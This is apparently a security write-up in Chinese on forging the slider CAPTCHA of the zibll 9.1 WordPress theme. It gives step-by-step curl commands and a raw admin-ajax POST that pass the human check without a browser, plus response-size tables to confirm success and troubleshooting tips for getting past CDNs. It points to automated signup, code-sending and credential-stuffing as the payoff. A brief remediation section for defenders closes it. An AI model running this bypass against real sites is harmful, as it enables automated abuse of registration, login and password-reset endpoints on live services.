# zibll 9.1 slider 人机验证纯程序化伪造（ticket / check / randstr）

## 0. 指纹与前提

- WordPress + 子比主题 **zibll 9.1**；`/wp-login.php` 全量 302 到主题登录页 `/user-sign/`。
- 版本锚点：主题 `style.css` → `Version: 9.1`；注册表单含
  `<input machine-verification="slider" type="hidden" name="captcha_mode" value="slider">`。
- 零账号、零 Cookie 起步；只要一次匿名 GET 拿 `PHPSESSID` 与页面内联 `_wpnonce`（该 nonce 跨会话恒定）。
- 通道：`curl -sk --noproxy '*'` 直连；有 CDN 时 `--resolve <host>:443:<源站IP>` 钉源站。走 mitm 代理会 TLS EOF 或响应被改写 → 全阴性假结论。
- 同一 cookie jar 串行发包，间隔 ≥ 3s。

## 1. 机制（为什么不需要浏览器）

1. 滑块挑战由前端**自己生成** `randstr = a(x)`，格式为
   `2位数字 + 随机小写字母 + 明文位移x + 随机小写字母 + 2位数字`，
   例：`23zumvcvlhzgugpaejbqjvspk137ipnalvlsazhapxv15` → 位移 x = 137。
   也就是说「正确答案」是客户端可读的明文。
2. `GET wp-content/themes/zibll/action/captcha.php?type=slider&randstr=a(x)`
   **一次请求**就把 `token` / `rand_str` / `check` / `time` 全部下发（无二次交互、无 PoW、无图形）。
3. 服务端只做两件事：解析 `randstr` 取出位移 x、与 `ticket` 内编码的位移比对；
   `check` 必须与会话下发的值一致。
   **没有行为轨迹校验**，`captcha[trail]` 传任意递增数组即可。
4. 前端的 `onSuccess` 只 `delete captcha.rand_str`、`delete captcha.token`，
   `getX` 写入的 `captcha.check` 反而被保留，`zib_ajax` 再把整个 `window.captcha` 序列化提交 —— 即
   `check` 是设计上就要随表单一起发出去的必填项。

结论：整条链路 = 1 次 GET（nonce）+ 1 次 GET（check）+ 本地字符串拼接。

## 2. 复现步骤

### 步骤 1：取会话与匿名 nonce
```bash
T='https://<HOST>'
curl -sk --noproxy '*' -c c.jar "$T/user-sign/?tab=signup" -o s.html -w '%{http_code} %{size_download}\n'
# => 200 / ~41819B, Set-Cookie: PHPSESSID=...
NONCE=$(grep -oE 'id="_wpnonce" name="_wpnonce" value="[A-Za-z0-9]+"' s.html | head -1 | sed 's/.*value="//;s/"//')
grep -oE 'name="captcha_mode" value="[a-z]+"' s.html    # => slider
grep -oE 'name="captcha_type" value="[a-z]+"' s.html    # => email
```

### 步骤 2：造 ticket 并换 check
```bash
TICKET='23zumvcvlhzgugpaejbqjvspk137ipnalvlsazhapxv15'   # a(137)
curl -sk --noproxy '*' -b c.jar -c c.jar \
  "$T/wp-content/themes/zibll/action/captcha.php?type=slider&randstr=$TICKET"
```
```json
HTTP 200 / 183B
{"token":"...","rand_str":"7434024914d9c8d77b4d5c48cdfee448","check":"16e0845f72b55632749384d6fb581e89","time":1794502821}
```

### 步骤 3：提交滑块材料（无浏览器、无拖拽）

```
POST /wp-admin/admin-ajax.php HTTP/1.1
Host: <HOST>
X-Requested-With: XMLHttpRequest
Referer: https://<HOST>/user-sign/?tab=signup
Origin: https://<HOST>
Cookie: PHPSESSID=<步骤1>
Content-Type: application/x-www-form-urlencoded

action=signup_captcha&name=zzprobe&email=<自控一次性邮箱>
&captcha_mode=slider&captcha_type=email&_wpnonce=<步骤1的非ce>&password2=<强随机>&captch=
&captcha[ticket]=23zumvcvlhzgugpaejbqjvspk137ipnalvlsazhapxv15
&captcha[randstr]=37434024914d9c8d77b4d521
&captcha[spliced]=true
&captcha[trail]=[0,1,2,3,4,5,6,5,4,3,2,1,0,1,2,3,4,5,6,5,4,3,2]
&captcha[check]=16e0845f72b55632749384d6fb581e89
```
```
HTTP/2 200 / 76B
{"error":1,"ys":"danger","msg":"验证码发送失败"}
```
→ 人机层已通过，请求进入**发码业务逻辑**（此例站点 wp_mail 失效，与本层无关）。

`captcha[randstr]` 的构造：实测为 `"3" + rand_str 前 21 字符 + "21"`
（`rand_str=7434024914d9c8d77b4d5c48cdfee448` → `37434024914d9c8d77b4d521`）。
`captcha[trail]` 只影响形态，任意轨迹数组均可。

### 步骤 4：真假分叉（必做）
同一会话、同一 `check`，**唯一**改动 `captcha[ticket]` 为 `a(50)`（编码位移 50，与 `rand_str` 内嵌 x=137 错位 87px，远超前端 offset=8 容差）：
```
HTTP/2 200 / 86B
{"error":1,"msg":"环境异常，人机验证失败"}
```
位移对 → 76B，位移错 → 86B，稳定二分 ⇒ 服务端确实在比对位移，步骤 3 是**真实通过**而非未校验的假阳性。

### 步骤 5：注册主接口同样穿透
把 `action` 换成 `user_signup`，滑块材料不变：
```
HTTP/2 200 / 68B
{"error":1,"msg":"请输入邮箱验证码"}
```
→ 注册侧的滑块同样被穿透，服务端已进入业务校验阶段。

## 3. 判据汇总

| 响应 | 含义 |
|---|---|
| 200 / 76B `{"error":1,"ys":"danger","msg":"验证码发送失败"}` | 人机层通过（进入发码业务） |
| 200 / 86B `{"error":1,"msg":"环境异常，人机验证失败"}` | 人机层拒绝（位移错位 / 缺 `check` / `check` 与 randstr 不配） |
| 200 / 98B `{"error":1,"msg":"环境异常，请刷新后重新提交"}` | 完全不带任何 `captcha[*]`（缺会话或 nonce 亦常见此态） |
| 200 / 68B `{"error":1,"msg":"请输入邮箱验证码"}` | `user_signup` 注册面穿透成功 |

字节数是与主题版本相关的经验值：**换目标必须先分别取 86B / 98B 两种基线**，不要只看 HTTP 状态码。

## 4. 源码依据（读目标自身静态资源得出，非推测）

- `wp-content/themes/zibll/js/slidercaptcha.min.js`：`onSuccess` 中只
  `delete captcha.rand_str, delete captcha.token`，`getX` 写入的 `captcha.check` **未删除**。
- `wp-content/themes/zibll/js/main.min.js` 的 `zib_ajax`：
  `e.captcha = JSON.parse(JSON.stringify(window.captcha))` ⇒ `check` 随表单一起序列化提交。
- ticket 生成函数 `a(t)` = 两位数字 + 等长随机字母 + 位移 + 等长随机字母 + 两位数字，
  与服务端解析逻辑一致 —— 服务端不校验字母部分随机性、不校验来源，只取位移。

## 5. 影响面

- `signup_captcha` / `resetpassword_captcha` / `signin_captcha` 共用同一
  `machine-verification="slider"`，即 **注册 / 发验证码 / 找回密码 / 登录** 四个面的人机对抗层同时失效。
- 绕过成本 = 1 次 GET + 1 次 GET + 本地字符串拼接，零浏览器、零行为轨迹、可无限重复 ⇒
  自动化注册 / 发码 / 撞库前奏不再有技术门槛。
- 边界：人机层被绕过 ≠ 取得账号。若站点邮件通道（wp_mail）本身失效，发码环节仍不可用，
  注册也无法完成 —— 此时只能交付「人机验证控制被完整绕过」，不要顺推成账号或数据获取。

## 6. 失败排查

- 恒 98B「环境异常，请刷新后重新提交」：cookie jar 与 nonce 不是同一次 GET 的，或 `_wpnonce` 正则没匹配上
  （换 `grep -oE 'name="_wpnonce" value="[^"]+"'`）。
- 恒 86B「人机验证失败」：① ticket 的位移与 `rand_str` 内嵌 x 不一致；② 用了别的会话/别的 randstr 的 `check`；
  ③ 漏传 `captcha[check]`（该字段必填）。
- 直接 POST `/user-sign/` 而不是 `/wp-admin/admin-ajax.php`：不进 ajax 分支，无效。
- 缺 `Referer` / `Origin` / `X-Requested-With`：部分实例一并校验来源。
- `/wp-content/themes/zibll/action/captcha.php` 404：主题路径被改名或非 zibll，改用别的手法。
- 全程 000 / TLS EOF：走了代理，改 `--noproxy '*'` 或用 `--resolve` 直连源站。

## 7. 修复要点（防守方）

1. 服务端生成随机位移并在**服务端**保存，只下发图像/切片，绝不下发含位移明文的 `randstr`；
2. `check` 一次性 + 短 TTL + 绑定会话与 randstr，使用后立即失效；
3. 校验轨迹的最小特征（点数、时间间隔、单调性），拒绝恒定/回环数组；
4. 对 `signup_captcha` / `resetpassword_captcha` / `signin_captcha` 增加按 IP + 按目标的频控。

## 8. 关联条目

- `zibll-9-1-user-signin-captcha-bypass-nonce-session`（id 28613）：同主题的**另一种**绕过 ——
  `user_signin` 处理器根本不校验滑块字段，整段省略 `captcha_mode`/`captch` 即进入口令比对（62B vs 98B）。
  两者互补：本条是「伪造合法票据真正过闸」（注册/发码面），那条是「服务端压根没校验」（登录面）。